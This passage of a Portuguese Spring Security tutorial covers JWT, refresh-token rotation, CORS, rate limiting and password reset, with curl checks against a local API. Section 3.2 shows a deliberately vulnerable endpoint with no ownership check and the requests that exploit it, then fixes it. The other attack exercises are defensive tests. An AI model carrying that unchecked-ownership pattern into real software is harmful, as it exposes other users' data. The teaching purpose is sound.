        try {
            repo.saveAndFlush(new Usuario(req.email().toLowerCase().trim(),
                encoder.encode(req.senha()), req.nome(), Set.of(user)));   // papel vem do SERVIDOR
        } catch (DataIntegrityViolationException e) {
            log.info("e-mail já cadastrado");       // resposta igual nos dois casos
        }
    }
}
```

**Verifique:**

```bash
curl -i -X POST localhost:8080/api/auth/cadastro -H 'Content-Type: application/json' \
  -d '{"email":"ana@x.com","senha":"senha-de-teste-123","nome":"Ana"}'          # 202

# repita o MESMO cadastro: a resposta deve ser idêntica (202), sem dizer que já existe
curl -i -X POST localhost:8080/api/auth/cadastro -H 'Content-Type: application/json' \
  -d '{"email":"ana@x.com","senha":"outra-senha-456","nome":"Ana"}'              # 202 também

curl -s -u ana@x.com:senha-de-teste-123 localhost:8080/api/privado/dados
```

```sql
select email, left(senha_hash, 7) as prefixo, length(senha_hash) from usuario;
-- $2a$12$ | 60   ← nunca a senha em claro
```

---

#### 2.2 Emitindo e validando JWT

**Objetivo:** login que devolve token, e API que o valida sem sessão.
**Usa:** tópico 4.

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-oauth2-resource-server</artifactId>
</dependency>
```

```yaml
app:
  jwt:
    secret: ${JWT_SECRET:troque-isto-por-um-segredo-de-pelo-menos-32-bytes}
    issuer: http://localhost:8080
    audience: app-web
    access-ttl: PT15M
```

```java
@Configuration
class JwtConfig {

    @Bean SecretKey chave(@Value("${app.jwt.secret}") String segredo) {
        return new SecretKeySpec(segredo.getBytes(StandardCharsets.UTF_8), "HmacSHA256");
    }

    @Bean JwtEncoder jwtEncoder(SecretKey chave) {
        return new NimbusJwtEncoder(new ImmutableSecret<>(chave));
    }

    @Bean JwtDecoder jwtDecoder(SecretKey chave, @Value("${app.jwt.issuer}") String emissor) {
        NimbusJwtDecoder decoder = NimbusJwtDecoder.withSecretKey(chave)
            .macAlgorithm(MacAlgorithm.HS256).build();
        decoder.setJwtValidator(JwtValidators.createDefaultWithIssuer(emissor));
        return decoder;
    }

    @Bean AuthenticationManager authenticationManager(AuthenticationConfiguration cfg) throws Exception {
        return cfg.getAuthenticationManager();
    }
}
```

```java
@Service
class TokenService {

    private final JwtEncoder encoder;
    private final String emissor, audiencia;
    private final Duration ttl;

    String emitir(UsuarioAutenticado u) {
        Instant agora = Instant.now();
        JwtClaimsSet claims = JwtClaimsSet.builder()
            .issuer(emissor).audience(List.of(audiencia))
            .subject(u.getId().toString())
            .issuedAt(agora).expiresAt(agora.plus(ttl))
            .id(UUID.randomUUID().toString())
            .claim("email", u.getUsername())
            .claim("roles", u.getAuthorities().stream().map(GrantedAuthority::getAuthority)
                .filter(a -> a.startsWith("ROLE_")).map(a -> a.substring(5)).toList())
            .build();
        return encoder.encode(JwtEncoderParameters.from(
            JwsHeader.with(MacAlgorithm.HS256).build(), claims)).getTokenValue();
    }
}
```

```java
@RestController
@RequestMapping("/api/auth")
class AuthController {

    private final AuthenticationManager authManager;
    private final TokenService tokens;

    @PostMapping("/login")
    TokenResposta login(@Valid @RequestBody LoginRequest req) {
        Authentication auth = authManager.authenticate(
            UsernamePasswordAuthenticationToken.unauthenticated(req.email(), req.senha()));
        return new TokenResposta(tokens.emitir((UsuarioAutenticado) auth.getPrincipal()), "Bearer", 900);
    }
}

record LoginRequest(@NotBlank @Email String email, @NotBlank String senha) {
    @Override public String toString() { return "LoginRequest[email=%s, senha=***]".formatted(email); }
}
record TokenResposta(String accessToken, String tokenType, long expiresIn) {}
```

```java
@Bean
JwtAuthenticationConverter conversor() {
    var authorities = new JwtGrantedAuthoritiesConverter();
    authorities.setAuthoritiesClaimName("roles");
    authorities.setAuthorityPrefix("ROLE_");
    var c = new JwtAuthenticationConverter();
    c.setJwtGrantedAuthoritiesConverter(authorities);
    return c;
}
```

```java
http.oauth2ResourceServer(o -> o.jwt(j -> j.jwtAuthenticationConverter(conversor())));
```

**Verifique:**

```bash
TOKEN=$(curl -s -X POST localhost:8080/api/auth/login -H 'Content-Type: application/json' \
  -d '{"email":"ana@x.com","senha":"senha-de-teste-123"}' | jq -r .accessToken)

echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null; echo    # leia o payload: NÃO é criptografado
curl -s -H "Authorization: Bearer $TOKEN" localhost:8080/api/eu | jq
curl -i -H "Authorization: Bearer $TOKEN.adulterado" localhost:8080/api/eu   # 401
```

**Exercício central:** copie o payload, troque `"roles":["USER"]` por `["ADMIN"]`, recodifique em Base64 e monte um token novo com a assinatura antiga. Confirme que a API devolve **401**. É a assinatura fazendo o trabalho dela.

---

#### 2.3 Erros padronizados na cadeia de filtros

**Objetivo:** 401 e 403 saírem no mesmo formato dos erros do controller.
**Usa:** tópicos 1 e 2.

```java
http.exceptionHandling(e -> e
    .authenticationEntryPoint((req, res, ex) -> problema(res, 401, "Não autenticado", req))
    .accessDeniedHandler((req, res, ex) -> problema(res, 403, "Acesso negado", req)));
```

```java
private static void problema(HttpServletResponse res, int status, String titulo, HttpServletRequest req)
        throws IOException {
    res.setStatus(status);
    res.setContentType(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
    res.setCharacterEncoding("UTF-8");
    res.getWriter().write("""
        {"type":"about:blank","title":"%s","status":%d,"instance":"%s"}"""
        .formatted(titulo, status, req.getRequestURI()));
}
```

```java
@RestControllerAdvice
class SegurancaExceptionHandler {

    @ExceptionHandler(AuthenticationException.class)
    ProblemDetail naoAutenticado(AuthenticationException ex) {
        ProblemDetail pd = ProblemDetail.forStatusAndDetail(HttpStatus.UNAUTHORIZED, "Credenciais inválidas");
        pd.setTitle("Não autenticado");
        return pd;      // mesma mensagem para e-mail inexistente e senha errada
    }
}
```

**Verifique** que os três cenários devolvem JSON no mesmo formato:

```bash
curl -s localhost:8080/api/eu | jq                                          # 401 (filtro)
curl -s -H "Authorization: Bearer $TOKEN_USER" localhost:8080/api/admin/usuarios | jq   # 403 (filtro)
curl -s -X POST localhost:8080/api/auth/login -H 'Content-Type: application/json' \
  -d '{"email":"naoexiste@x.com","senha":"qualquer-coisa"}' | jq            # 401 (controller)
```

E compare: o login com e-mail inexistente e o login com senha errada devem produzir respostas **idênticas**, byte a byte.

---

### Nível 3 — Intermediário

#### 3.1 Refresh token com rotação

**Objetivo:** sessão longa sem token longo, e detecção de roubo.
**Usa:** tópico 4.

```sql
-- V11__refresh_token.sql
create table refresh_token (
  id         bigint generated always as identity primary key,
  usuario_id bigint      not null references usuario(id) on delete cascade,
  token_hash varchar(64) not null unique,          -- SHA-256, nunca o token puro
  familia    uuid        not null,
  expira_em  timestamptz not null,
  usado      boolean     not null default false,
  criado_em  timestamptz not null default now()
);
create index idx_refresh_familia on refresh_token (familia);
```

```java
@Service
class RefreshService {

    @Transactional
    public TokenResposta renovar(String refreshBruto) {
        String hash = sha256(refreshBruto);
        RefreshToken token = repo.findByTokenHash(hash)
            .orElseThrow(() -> new BadCredentialsException("Refresh token inválido"));

        if (token.isUsado()) {                              // reuso = provável roubo
            repo.revogarFamilia(token.getFamilia());
            log.warn("reuso detectado usuario={} familia={}", token.getUsuarioId(), token.getFamilia());
            throw new BadCredentialsException("Sessão encerrada por segurança");
        }
        if (token.getExpiraEm().isBefore(Instant.now())) {
            throw new BadCredentialsException("Refresh token expirado");
        }

        token.marcarUsado();                                // rotação
        return emitirPar(carregar(token.getUsuarioId()), token.getFamilia());
    }

    static String sha256(String v) {
        try {
            return HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256")
                .digest(v.getBytes(StandardCharsets.UTF_8)));
        } catch (NoSuchAlgorithmException e) { throw new IllegalStateException(e); }
    }
}
```

```java
static String gerarOpaco() {
    byte[] b = new byte[32];
    new SecureRandom().nextBytes(b);                        // SecureRandom, nunca Random
    return Base64.getUrlEncoder().withoutPadding().encodeToString(b);
}
```

**Verifique o ciclo inteiro:**

```bash
R1=$(curl -s -X POST localhost:8080/api/auth/login -H 'Content-Type: application/json' \
     -d '{"email":"ana@x.com","senha":"senha-de-teste-123"}' | jq -r .refreshToken)

R2=$(curl -s -X POST localhost:8080/api/auth/refresh -H 'Content-Type: application/json' \
     -d "{\"refreshToken\":\"$R1\"}" | jq -r .refreshToken)     # ok, token novo

curl -i -X POST localhost:8080/api/auth/refresh -H 'Content-Type: application/json' \
     -d "{\"refreshToken\":\"$R1\"}"                            # 401: reuso detectado

curl -i -X POST localhost:8080/api/auth/refresh -H 'Content-Type: application/json' \
     -d "{\"refreshToken\":\"$R2\"}"                            # 401 TAMBÉM: a família caiu
```

```sql
select left(token_hash, 10) as hash, usado, familia from refresh_token order by criado_em;
-- nenhuma linha guarda o token em claro
```

---

#### 3.2 BOLA: o ataque de trocar o número

**Objetivo:** reproduzir a falha nº 1 em APIs e corrigi-la de duas formas.
**Usa:** tópico 8.

```java
// VULNERÁVEL: autentica, mas não confere o dono
@GetMapping("/api/pedidos/{id}")
PedidoDto buscar(@PathVariable Long id) { return PedidoDto.de(repo.findById(id).orElseThrow()); }
```

```bash
# crie dois usuários e um pedido para cada um, depois:
curl -s -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/1 | jq   # dela:  200
curl -s -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/2 | jq   # do Bruno: 200 ← FALHA
```

```java
// CORREÇÃO 1 — o dono entra na consulta (preferida: o dado nem é carregado)
@GetMapping("/api/pedidos/{id}")
PedidoDto buscar(@PathVariable Long id, @AuthenticationPrincipal UsuarioAutenticado u) {
    return repo.findByIdAndClienteId(id, u.getId())
        .map(PedidoDto::de)
        .orElseThrow(() -> new RecursoNaoEncontrado("pedido", id));   // 404, não 403
}
```

```java
// CORREÇÃO 2 — bean de autorização, reutilizável em vários métodos
@Component("pedidoAuth")
class PedidoAuthorization {
    private final PedidoRepository repo;
    public boolean ehDono(Long pedidoId, Authentication auth) {
        return auth.getPrincipal() instanceof UsuarioAutenticado u
            && repo.existsByIdAndClienteId(pedidoId, u.getId());
    }
}

@PreAuthorize("hasRole('ADMIN') or @pedidoAuth.ehDono(#id, authentication)")
public PedidoDto detalhar(Long id) { /* … */ }
```

```java
@Configuration @EnableMethodSecurity
class MethodSecurityConfig {}          // sem isto, @PreAuthorize é DECORAÇÃO: não dá erro, só não funciona
```

**Verifique:**

```bash
curl -i -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/2    # 404 agora
curl -i -H "Authorization: Bearer $TOKEN_ADMIN" localhost:8080/api/pedidos/2  # 200
curl -i -H "Authorization: Bearer $TOKEN_ANA" localhost:8080/api/pedidos/1    # 200 (o dela)
```

**Por que 404 e não 403:** responder 403 confirma que o pedido 2 existe. Em uma API pública, isso é vazamento de informação.

**Vá além:** repita o teste no `DELETE` e na listagem. É comum alguém proteger o `GET` e esquecer os outros.

---

#### 3.3 CORS para o front local, sem abrir tudo

**Objetivo:** fazer um front em outra porta funcionar, entendendo o preflight.
**Usa:** tópico 9.

```bash
mkdir -p /tmp/front && cat > /tmp/front/index.html <<'HTML'
<!doctype html><meta charset="utf-8"><title>teste CORS</title>
<button onclick="chamar()">Chamar a API</button><pre id="saida"></pre>
<script>
async function chamar() {
  try {
    const r = await fetch('http://localhost:8080/api/publico/ping', {
      headers: { 'X-Correlation-Id': 'front-teste' }     // cabeçalho custom força o preflight
    });
    document.getElementById('saida').textContent = await r.text();
  } catch (e) { document.getElementById('saida').textContent = 'ERRO: ' + e; }
}
</script>
HTML
cd /tmp/front && python3 -m http.server 3000
```

Abra `http://localhost:3000` e clique. O console mostra o erro de CORS. Agora configure:

```java
@Bean
CorsConfigurationSource corsConfigurationSource(
        @Value("${app.cors.origens}") List<String> origens) {
    var cfg = new CorsConfiguration();
    cfg.setAllowedOrigins(origens);                       // lista EXATA, nunca "*"
    cfg.setAllowedMethods(List.of("GET","POST","PUT","PATCH","DELETE","OPTIONS"));
    cfg.setAllowedHeaders(List.of("Authorization","Content-Type","X-Correlation-Id"));
    cfg.setExposedHeaders(List.of("Location"));
    cfg.setAllowCredentials(false);
    cfg.setMaxAge(Duration.ofHours(1));

    var source = new UrlBasedCorsConfigurationSource();
    source.registerCorsConfiguration("/api/**", cfg);
    return source;
}
```

```yaml
app.cors.origens: [ "http://localhost:3000" ]
```

```java
http.cors(Customizer.withDefaults());      // precisa estar NA cadeia
```

**Verifique o preflight na mão:**

```bash
curl -i -X OPTIONS localhost:8080/api/publico/ping \
  -H "Origin: http://localhost:3000" \
  -H "Access-Control-Request-Method: GET" \
  -H "Access-Control-Request-Headers: x-correlation-id"
# 200 + Access-Control-Allow-Origin: http://localhost:3000

curl -i -X OPTIONS localhost:8080/api/publico/ping -H "Origin: http://malicioso.com" \
  -H "Access-Control-Request-Method: GET"
# 403 Invalid CORS request

curl -s localhost:8080/api/publico/ping    # funciona: curl ignora CORS — ele NÃO protege a API
```

A última linha é a lição do exercício.

---

### Nível 4 — Avançado

#### 4.1 Rate limit no login

**Objetivo:** tornar força bruta inviável sem trancar o usuário legítimo.
**Usa:** tópico 10.

```java
@Component
class RateLimitFilter extends OncePerRequestFilter {

    private static final int LIMITE = 5;
    private static final Duration JANELA = Duration.ofMinutes(1);
    private final StringRedisTemplate redis;

    RateLimitFilter(StringRedisTemplate redis) { this.redis = redis; }

    @Override
    protected boolean shouldNotFilter(HttpServletRequest req) {
        return !(req.getRequestURI().startsWith("/api/auth/") && "POST".equals(req.getMethod()));
    }

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {

        long bucket = Instant.now().getEpochSecond() / JANELA.toSeconds();
        String chave = "rl:%s:%s:%d".formatted(req.getRequestURI(), req.getRemoteAddr(), bucket);

        Long atual = redis.opsForValue().increment(chave);
        if (atual != null && atual == 1L) redis.expire(chave, JANELA);

        if (atual != null && atual > LIMITE) {
            res.setStatus(429);
            res.setHeader("Retry-After", String.valueOf(JANELA.toSeconds()));
            res.setHeader("X-RateLimit-Limit", String.valueOf(LIMITE));
            res.setHeader("X-RateLimit-Remaining", "0");
            res.setContentType(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
            res.getWriter().write("""
                {"title":"Muitas tentativas","status":429,"detail":"Aguarde um minuto"}""");
            return;
        }
        res.setHeader("X-RateLimit-Remaining", String.valueOf(Math.max(0, LIMITE - (atual == null ? 0 : atual))));
        chain.doFilter(req, res);
    }
}
```

```java
// e o contador por CONTA, com atraso progressivo em vez de bloqueio permanente
@Component
class TentativasDeLogin {

    @EventListener @Transactional
    public void falhou(AuthenticationFailureBadCredentialsException e) {
        repo.findByEmailIgnoreCase(String.valueOf(e.getAuthentication().getName()))
            .ifPresent(u -> { u.registrarFalha(); if (u.getFalhasLogin() >= 10) u.bloquearPor(Duration.ofMinutes(15)); });
    }

    @EventListener @Transactional
    public void sucesso(AuthenticationSuccessEvent e) {
        repo.findByEmailIgnoreCase(e.getAuthentication().getName()).ifPresent(Usuario::zerarFalhas);
    }
}
```

**Verifique:**

```bash
for i in $(seq 1 7); do
  printf "tentativa %s -> " $i
  curl -s -o /dev/null -w "%{http_code}\n" -X POST localhost:8080/api/auth/login \
    -H 'Content-Type: application/json' -d '{"email":"ana@x.com","senha":"errada"}'
done
```

```text
tentativa 1 -> 401
...
tentativa 5 -> 401
tentativa 6 -> 429
tentativa 7 -> 429
```

```bash
redis-cli KEYS 'rl:*'      # veja a chave e o TTL
```

**Pergunta do exercício:** por que bloquear a **conta** para sempre após N falhas é uma má ideia? (O atacante erra de propósito e tranca a vítima para fora: a defesa vira o ataque.)

---

#### 4.2 Recuperação de senha que não vaza nada

**Objetivo:** o fluxo mais delicado da autenticação, feito direito.
**Usa:** tópicos 3, 4 e 10.

```sql
-- V12__reset_senha.sql
create table reset_senha (
  id         bigint generated always as identity primary key,
  usuario_id bigint      not null references usuario(id) on delete cascade,
  token_hash varchar(64) not null unique,
  expira_em  timestamptz not null,
  usado      boolean     not null default false,
  criado_em  timestamptz not null default now()
);
```

```java
@Service
class ResetSenhaService {

    @Transactional
    public void solicitar(String email) {
        repo.findByEmailIgnoreCase(email).ifPresent(u -> {
            String token = gerarOpaco();                            // 32 bytes de SecureRandom
            resets.save(new ResetSenha(u.getId(), sha256(token),    // guarda só o HASH
                Instant.now().plus(Duration.ofMinutes(30))));
            eventos.publishEvent(new ResetSolicitado(u.getEmail(), token));   // envio assíncrono
        });
        // NADA fora do ifPresent: a resposta é 202 exista ou não o e-mail
    }

    @Transactional
    public void redefinir(String token, String novaSenha) {
        ResetSenha r = resets.findByTokenHash(sha256(token))
            .filter(x -> !x.isUsado())
            .filter(x -> x.getExpiraEm().isAfter(Instant.now()))
            .orElseThrow(() -> new TokenInvalido("Link inválido ou expirado"));

        Usuario u = usuarios.findById(r.getUsuarioId()).orElseThrow();
        if (encoder.matches(novaSenha, u.getSenhaHash()))
            throw new RegraDeNegocio("A nova senha deve ser diferente da atual");

        u.definirSenha(encoder.encode(novaSenha));
        u.incrementarTokenVersion();            // derruba os JWT antigos
        refreshTokens.revogarTodosDoUsuario(u.getId());
        r.marcarUsado();                        // uso ÚNICO
        eventos.publishEvent(new SenhaAlterada(u.getEmail()));     // avisa a vítima de um eventual roubo
    }
}
```

```java
@PostMapping("/esqueci-senha")
@ResponseStatus(HttpStatus.ACCEPTED)
void esqueci(@Valid @RequestBody EmailRequest req) { service.solicitar(req.email()); }
```

**Verifique os seis pontos:**

```bash
# 1) e-mail existente e 2) inexistente devem responder IGUAL
curl -i -X POST localhost:8080/api/auth/esqueci-senha -H 'Content-Type: application/json' \
  -d '{"email":"ana@x.com"}'          # 202
curl -i -X POST localhost:8080/api/auth/esqueci-senha -H 'Content-Type: application/json' \
  -d '{"email":"naoexiste@x.com"}'    # 202, mesmo corpo, tempo parecido
```

```sql
-- 3) o banco guarda só o hash
select left(token_hash, 12), expira_em, usado from reset_senha;
```

```bash
# 4) redefinir funciona uma vez
curl -i -X POST localhost:8080/api/auth/redefinir-senha -H 'Content-Type: application/json' \
  -d "{\"token\":\"$TOKEN_DO_LOG\",\"novaSenha\":\"nova-senha-de-teste-9\"}"    # 204

# 5) o MESMO token de novo
curl -i -X POST localhost:8080/api/auth/redefinir-senha -H 'Content-Type: application/json' \
  -d "{\"token\":\"$TOKEN_DO_LOG\",\"novaSenha\":\"outra-senha-ainda\"}"        # 400

# 6) o access token antigo parou de valer
curl -i -H "Authorization: Bearer $TOKEN_ANTIGO" localhost:8080/api/eu          # 401
```

---

### Nível 5 — Desafio

#### 5.1 Endureça a API e prove com testes

**Objetivo:** fechar a fase. Sem solução: só critérios e pontos de partida.
**Usa:** tópicos 7 a 11.

**O que construir sobre o que você já tem:**

1. Papéis e permissões no banco (`papel_permissao`), com `/api/admin/**` só para `ADMIN` e uma hierarquia `ADMIN > GERENTE > USER`.
2. Cabeçalhos de segurança: CSP restritiva, HSTS, `nosniff`, `frame-ancestors 'none'`, `Referrer-Policy`.
3. Auditoria das ações sensíveis (login, falha, troca de senha, mudança de papel) em tabela própria, sem dado sensível.
4. Suíte de testes de segurança que **prova as negativas**.
5. CI no GitHub Actions rodando os testes, `gitleaks` e o OWASP Dependency-Check.

**Critérios de aceite:**

```text
[ ] USER recebe 403 em /api/admin/**; sem token, 401
[ ] Usuário A recebe 404 ao pedir o recurso de B (em GET, PUT e DELETE)
[ ] curl -I mostra HSTS, CSP, nosniff, X-Frame-Options e Referrer-Policy
[ ] 6ª tentativa de login em 1 minuto devolve 429 com Retry-After
[ ] Nenhum erro devolve stack trace, SQL ou nome de classe
[ ] "papeis":["ADMIN"] no corpo do cadastro é recusado ou ignorado
[ ] Trocar a senha invalida todos os tokens anteriores
[ ] gitleaks não acha segredo nenhum no histórico
[ ] A suíte tem ao menos 10 testes NEGATIVOS e todos passam no CI
```

**Pontos de partida:**

```java
@Test void usuarioNaoAcessaRecursoDeOutro() throws Exception {
    mvc.perform(get("/api/pedidos/2").with(jwt().jwt(j -> j.subject("1"))))
       .andExpect(status().isNotFound());
}

@Test void cadastroIgnoraPapelEnviado() throws Exception { /* … */ }
@Test void tokenAdulteradoDa401() throws Exception { /* … */ }
@Test void sextaTentativaDa429() throws Exception { /* … */ }
```

```yaml
# .github/workflows/seguranca.yml
name: seguranca
on: [push, pull_request]
jobs:
  checagens:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 0 }
      - uses: gitleaks/gitleaks-action@v2
      - uses: actions/setup-java@v4
        with: { distribution: temurin, java-version: '25' }
      - run: ./mvnw -B verify
      - run: ./mvnw -B org.owasp:dependency-check-maven:check
```

Quando os nove critérios passarem, você terá uma API de autenticação que resiste aos ataques mais comuns — e, mais importante, **testes que provam isso** a cada commit. A Fase 7 transforma essa suíte em algo completo.

---

## Projeto integrador: API de autenticação e perfis

**Objetivo:** construir uma API REST com **cadastro, login, recuperação de senha e perfis de acesso (administrador e usuário)**, aplicando os 11 tópicos. É a base de identidade que vai reaparecer nas Fases 7 (testes), 9 (mensageria) e 10 (gateway).

### Requisitos funcionais

| # | Requisito | Tópicos |
| --- | --- | --- |
| RF1 | **Cadastro** de usuário com e-mail e senha (perfil `USER` por padrão) | 2, 3, 8 |
| RF2 | **Login** que devolve *access token* (JWT, 15 min) e *refresh token* | 2, 4 |
| RF3 | **Renovação** do token com **rotação** do refresh token | 4 |
| RF4 | **Logout** (revoga o refresh token) | 4 |
| RF5 | **Recuperação de senha**: pedido por e-mail, link/token de uso único com expiração, redefinição | 3, 10 |
| RF6 | **Perfil do usuário**: `GET/PUT /api/eu` (só o próprio) | 8 |
| RF7 | **Área administrativa**: listar usuários, alterar perfil, desativar conta (só `ADMIN`) | 7 |
| RF8 | Troca de senha invalida tokens antigos (`tokenVersion`) | 4 |

### Requisitos de segurança

| # | Requisito | Tópicos |
| --- | --- | --- |
| RS1 | Senhas com **BCrypt** (custo medido) e tamanho mínimo/máximo validado | 3 |
| RS2 | **Mensagens uniformes** em login e recuperação (sem enumerar usuários) | 2, 10 |
| RS3 | **Rate limit** em login, cadastro e recuperação (429 + `Retry-After`) | 10 |
| RS4 | Bloqueio temporário/atraso progressivo após falhas consecutivas | 10 |
| RS5 | **CORS** com lista explícita de origens, por perfil de ambiente | 9 |
| RS6 | Cabeçalhos de segurança (CSP, nosniff, frame-ancestors, HSTS) | 10 |
| RS7 | **Nenhum segredo** no repositório; JWT secret/chaves por variável de ambiente | 4, 10 |
| RS8 | DTOs de entrada/saída; **nunca** entidade exposta; **sem mass assignment** | 8, 11 |
| RS9 | Erros em `ProblemDetail`, sem vazar detalhes internos | 10 |
| RS10 | Logs de auditoria (login, falha, troca de senha, ação admin), sem dados sensíveis | 10 |

### Endpoints sugeridos

```text
POST   /api/auth/cadastro            público
POST   /api/auth/login               público
POST   /api/auth/refresh             público (envia refresh token)
POST   /api/auth/logout              autenticado
POST   /api/auth/esqueci-senha       público (sempre responde 202)
POST   /api/auth/redefinir-senha     público (token de uso único)
GET    /api/eu                       USER ou ADMIN
PUT    /api/eu                       USER ou ADMIN (só o próprio)
PUT    /api/eu/senha                 autenticado (exige senha atual)
GET    /api/admin/usuarios           ADMIN
PATCH  /api/admin/usuarios/{id}/papeis    ADMIN
PATCH  /api/admin/usuarios/{id}/ativo     ADMIN
```

### Modelo de dados (migrations Flyway)

```sql
create table usuario (
  id            bigint generated always as identity primary key,
  email         varchar(180) not null,
  senha_hash    varchar(100) not null,
  ativo         boolean      not null default true,
  token_version integer      not null default 0,
  falhas_login  integer      not null default 0,
  bloqueado_ate timestamptz,
  criado_em     timestamptz  not null default now(),
  constraint uk_usuario_email unique (email)
);

create table papel (
  id   bigint generated always as identity primary key,
  nome varchar(40) not null unique
);
insert into papel(nome) values ('ADMIN'), ('USER');

create table usuario_papel (
  usuario_id bigint not null references usuario(id),
  papel_id   bigint not null references papel(id),
  primary key (usuario_id, papel_id)
);

create table refresh_token (
  id          bigint generated always as identity primary key,
  usuario_id  bigint      not null references usuario(id),
  token_hash  varchar(64) not null unique,          -- SHA-256 do token (nunca o token puro)
  familia     uuid        not null,                 -- detecta reuso (rotação)
  expira_em   timestamptz not null,
  usado       boolean     not null default false,
  criado_em   timestamptz not null default now()
);

create table reset_senha (
  id          bigint generated always as identity primary key,
  usuario_id  bigint      not null references usuario(id),
  token_hash  varchar(64) not null unique,
  expira_em   timestamptz not null,                 -- ex.: 30 minutos
  usado       boolean     not null default false
);

create table auditoria (
  id         bigint generated always as identity primary key,
  usuario_id bigint,
  acao       varchar(60) not null,                  -- LOGIN_OK, LOGIN_FALHA, SENHA_TROCADA…
  ip         varchar(45),
  criado_em  timestamptz not null default now()
);
```

Por que guardar **hash** do refresh token e do token de recuperação: se o banco vazar, os tokens **não podem ser usados**, pelo mesmo motivo das senhas. Como são aleatórios e de alta entropia, **SHA-256** basta (BCrypt seria desnecessário).

### Fluxo da recuperação de senha (e as armadilhas)

```text
1. POST /esqueci-senha {email}
   → SEMPRE responde 202 "se o e-mail existir, enviaremos instruções" (não enumera)
   → se existe: gera token aleatório (≥128 bits), guarda só o HASH, expira em 30 min,
                envia link por e-mail (assíncrono, AFTER_COMMIT: Fase 4)
2. Usuário abre o link com o token
3. POST /redefinir-senha {token, novaSenha}
   → busca pelo hash, confere expiração e "usado"
   → grava novo hash BCrypt, marca token como usado, incrementa tokenVersion,
     revoga refresh tokens do usuário
4. (opcional) avisa por e-mail "sua senha foi alterada"
```

Geração do token seguro:

```java
String gerarToken() {
    byte[] bytes = new byte[32];
    new SecureRandom().nextBytes(bytes);                              // NÃO use Random/UUID previsível
    return Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);
}

String hash(String token) {
    try {
        return HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256")
            .digest(token.getBytes(StandardCharsets.UTF_8)));
    } catch (NoSuchAlgorithmException e) { throw new IllegalStateException(e); }
}
```

### Estrutura sugerida

```text
src/main/java/br/com/exemplo/seguranca
├─ config/        SecurityConfig, JwtConfig, CorsConfig, PropriedadesApp (@ConfigurationProperties)
├─ auth/          AuthController, AuthService, TokenService, RefreshTokenService, ResetSenhaService
├─ usuario/       Usuario, Papel, UsuarioRepository, UsuarioDetailsService, UsuarioController
├─ admin/         AdminController, AdminService
├─ ratelimit/     RateLimitFilter (Bucket4j + Redis)
├─ auditoria/     AuditoriaService, eventos (Spring Events)
└─ erro/          GlobalExceptionHandler (ProblemDetail), exceções de domínio
```

Use **eventos** (Fase 4) para auditoria e envio de e-mail, desacoplando o fluxo principal.

### Roteiro de implementação

1. **Base:** projeto, Postgres (docker-compose), Flyway, entidades e migrations.
2. **Cadastro e BCrypt**, com validação e mensagem uniforme.
3. **Login + JWT** (`TokenService`, `JwtEncoder/Decoder`) e a cadeia `STATELESS`.
4. **Resource Server**, conversor de authorities e regras por papel (`/api/admin/**`).
5. **Refresh com rotação** e logout; `tokenVersion`.
6. **Recuperação de senha** com token hasheado, expiração e uso único.
7. **Posse do dado** (`/api/eu`) e `@PreAuthorize` nos serviços administrativos.
8. **CORS, cabeçalhos, rate limit, auditoria** e tratamento de erros.
9. **Testes de segurança** (negativos) e *scan* de dependências/segredos.
10. **README** com variáveis de ambiente, decisões e ameaças consideradas.

### Critérios de aceite

- `USER` **não** acessa `/api/admin/**` (403), e sem token recebe 401.
- `USER` A **não** lê nem altera dados de `USER` B.
- Mesmo e-mail inexistente e senha errada devolvem **a mesma resposta**.
- Reutilizar um refresh token já usado **invalida a família inteira**.
- Após redefinir a senha, tokens antigos **param de funcionar**.
- O 6º login errado em 1 minuto devolve **429**.
- Nenhum segredo no Git (verificado com `gitleaks`).
- Nenhum erro devolve stack trace ou mensagem de banco.

### Extras (desafios)

- **2FA com TOTP** (aplicativo autenticador).
- **Login social** com Google/GitHub vinculado ao usuário local (tópico 6).
- Trocar o provedor local por **Keycloak** e transformar a API em *Resource Server* puro.
- **Chaves assimétricas (RS256)** com endpoint **JWKS** e rotação de chaves.
- Verificação de e-mail no cadastro (link de confirmação).
- **Auditoria** consultável por admin, com paginação e filtros.
- Verificar senhas vazadas via *Have I Been Pwned* (*k-anonymity*).

---

## Checklist de domínio

Marque apenas o que você consegue **explicar e demonstrar de memória**, sem consultar.

### Spring Security

- [ ] Descrevo a cadeia de filtros e o caminho de uma requisição até o controller.
- [ ] Configuro `SecurityFilterChain` com DSL de lambdas e termino com *deny by default*.
- [ ] Sei o que são `Authentication`, `AuthenticationManager`, `UserDetailsService` e `SecurityContext`.
- [ ] Diferencio sessão com estado e `STATELESS`, e sei quando usar cada uma.

### Autenticação, autorização e senhas

- [ ] Distingo 401 de 403 e mensagens que não enumeram usuários.
- [ ] Implemento `UserDetailsService` e login por endpoint com `AuthenticationManager`.
- [ ] Explico hash, salt e custo, e por que SHA-256 puro **não** serve para senhas.
- [ ] Uso `BCryptPasswordEncoder`/`DelegatingPasswordEncoder` e migro algoritmos.
- [ ] Conheço o limite de 72 bytes do BCrypt e valido tamanho de senha.

### JWT, OAuth 2.0 e OIDC

- [ ] Explico header, payload e assinatura, e por que JWT **não** é criptografia.
- [ ] Diferencio HS256 de RS256/ES256 e escolho conforme a arquitetura.
- [ ] Implemento access + refresh token com **rotação** e estratégia de revogação.
- [ ] Valido `iss`, `aud` e `exp`, e fixo o algoritmo esperado.
- [ ] Desenho o fluxo **Authorization Code + PKCE** e explico `state`, `nonce` e PKCE.
- [ ] Sei quando usar *Client Credentials* e por que *Implicit* e *Password* são obsoletos.
- [ ] Distingo OAuth 2.0 (autorização) de OIDC (identidade) e **ID token** de **access token**.
- [ ] Identifico usuário externo por (`iss`, `sub`), não por e-mail.

### RBAC e permissões

- [ ] Explico `ROLE_` versus authority e evito `hasRole("ROLE_X")`.
- [ ] Modelo usuário, papel e permissão no banco.
